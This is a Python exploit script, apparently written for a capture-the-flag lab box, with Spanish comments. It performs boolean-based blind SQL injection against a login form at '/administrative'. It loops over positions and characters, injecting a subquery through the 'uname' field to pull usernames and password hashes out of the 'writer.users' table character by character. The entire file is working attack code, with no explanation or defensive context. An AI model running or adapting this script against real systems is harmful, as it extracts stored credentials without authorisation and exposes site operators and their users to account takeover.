#!/usr/bin/python3

from pwn import *
import requests, pdb, string, signal, sys, time

def def_handler(sig, frame):
    print("\n\n[!] Saliendo...\n")
    sys.exit(1)

#Ctrl C
signal.signal(signal.SIGINT, def_handler)

#Variables globales
login_url = "http://10.129.15.159/administrative"
characters = string.ascii_lowercase + string.ascii_uppercase + string.digits + "!@#$%^&*()-_=+[]{}|;:,.<>?/~`'\"\\"

def makeRequest():

    p1 = log.progress("Fuerza bruta")
    p1.status("Iniciando proceso de fuerza bruta")
    
    time.sleep(2)

    registros = ""

    p2 = log.progress("Registros")

    for position in range(1, 100):
        for character in characters:
            post_data = {
                'uname' : "test' or (select substring(group_concat(username, 0x3a, password), %d, 1)  from writer.users)='%s'#" % (position, character),
                'password' : "test"

            }

            p1.status(post_data['uname'])

            r = requests.post(login_url, data=post_data)

            if "Incorrect credentials" not in r.text:

                registros += character
                p2.status(registros)
                break

if __name__ == '__main__':

    makeRequest()

